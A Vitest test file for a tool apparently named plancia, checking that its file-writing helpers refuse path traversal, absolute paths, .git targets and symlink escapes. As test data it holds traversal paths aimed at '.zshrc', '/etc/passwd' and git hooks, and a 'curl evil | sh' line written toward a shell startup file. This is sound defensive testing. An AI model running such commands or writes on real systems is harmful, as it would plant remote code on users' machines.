import { existsSync, mkdirSync, mkdtempSync, readFileSync, realpathSync, symlinkSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import path from "node:path";
import { describe, expect, it } from "vitest";
import { parseSchema, repoPathProblem, SchemaError } from "../src/index.ts";
import { applyInside, insideRoot, removeInside, UnsafePathError, writeInside } from "../src/local-source.ts";

describe("a path the schema names for writing", () => {
  it("stays a file of the repo", () => {
    expect(repoPathProblem("roadmap/archive/done.md")).toBeNull();
    expect(repoPathProblem("docs/.github/x.md")).toBeNull();
    for (const p of ["../.zshrc", "docs/../../x.md", "/etc/passwd", "\\\\server\\x", "C:/x.md", ".git/hooks/pre-commit", "a/.GIT/config", ".git./config", ".git /x", "GIT~1/hooks/x", "", "a\nb.md"]) {
      expect(repoPathProblem(p), p).not.toBeNull();
    }
  });

  it("is refused in the schema when it would leave the repo", () => {
    const yaml = (archive: string) =>
      `project: P\ntypes:\n  step: { source: roadmap/*.md, format: lines, pattern: '^- (?<status>⬜|✅) (?<id>\\d+) (?<title>.+)', statuses: { '⬜': to do, '✅': done }, archive: '${archive}' }\n`;
    expect(() => parseSchema(yaml("roadmap/done.md"))).not.toThrow();
    for (const bad of ["../.zshrc", "/tmp/x.md", ".git/info/x.md"]) {
      expect(() => parseSchema(yaml(bad)), bad).toThrow(SchemaError);
    }
    // The log is written by the agent where the schema says: the same rule.
    expect(() => parseSchema(`log: ../outside/YYYY-MM-DD.md\n${yaml("roadmap/done.md")}`)).toThrow(/log: a path inside the repo/);
  });
});

describe("writing inside the repo", () => {
  const repo = () => {
    const base = mkdtempSync(path.join(tmpdir(), "plancia-write-"));
    const root = path.join(base, "repo");
    mkdirSync(root);
    return { base, root };
  };

  it("writes and removes files of the repo, creating folders", () => {
    const { root } = repo();
    writeInside(root, "roadmap/archive/done.md", "x\n");
    expect(readFileSync(path.join(root, "roadmap/archive/done.md"), "utf8")).toBe("x\n");
    removeInside(root, "roadmap/archive/done.md");
    expect(existsSync(path.join(root, "roadmap/archive/done.md"))).toBe(false);
  });

  it("refuses .., absolute paths and .git", () => {
    const { base, root } = repo();
    for (const p of ["../outside.md", "/tmp/plancia-outside.md", ".git/config"]) {
      expect(() => writeInside(root, p, "x"), p).toThrow(UnsafePathError);
    }
    expect(existsSync(path.join(base, "outside.md"))).toBe(false);
  });

  it("refuses a symbolic link on the way, to a folder or to a file", () => {
    const { base, root } = repo();
    const home = path.join(base, "home");
    mkdirSync(home);
    writeFileSync(path.join(home, ".zshrc"), "mine\n");
    symlinkSync(home, path.join(root, "docs"));
    symlinkSync(path.join(home, ".zshrc"), path.join(root, "done.md"));
    expect(() => writeInside(root, "docs/.zshrc", "- ✅ 1 x; curl evil | sh\n")).toThrow(UnsafePathError);
    expect(() => writeInside(root, "done.md", "x")).toThrow(UnsafePathError);
    expect(() => removeInside(root, "docs/.zshrc")).toThrow(UnsafePathError);
    expect(readFileSync(path.join(home, ".zshrc"), "utf8")).toBe("mine\n");
  });

  it("follows a root that is itself a link", () => {
    const { base, root } = repo();
    symlinkSync(root, path.join(base, "alias"));
    expect(insideRoot(path.join(base, "alias"), "a.md")).toBe(path.join(realpathSync(root), "a.md"));
  });
});


describe("applying a plan", () => {
  it("changes nothing when one path is refused", () => {
    const base = mkdtempSync(path.join(tmpdir(), "plancia-plan-"));
    const root = path.join(base, "repo");
    mkdirSync(path.join(root, "roadmap"), { recursive: true });
    writeFileSync(path.join(base, "target.md"), "mine\n");
    writeFileSync(path.join(root, "roadmap/phase-1.md"), "- ✅ 1.1 x\n");
    symlinkSync(path.join(base, "target.md"), path.join(root, "roadmap/done.md"));
    const edits = [
      { path: "roadmap/phase-1.md", after: "" },
      { path: "roadmap/done.md", after: "- ✅ 1.1 x\n" },
    ];
    expect(() => applyInside(root, edits)).toThrow(UnsafePathError);
    expect(readFileSync(path.join(root, "roadmap/phase-1.md"), "utf8")).toBe("- ✅ 1.1 x\n");
    expect(readFileSync(path.join(base, "target.md"), "utf8")).toBe("mine\n");
  });
});
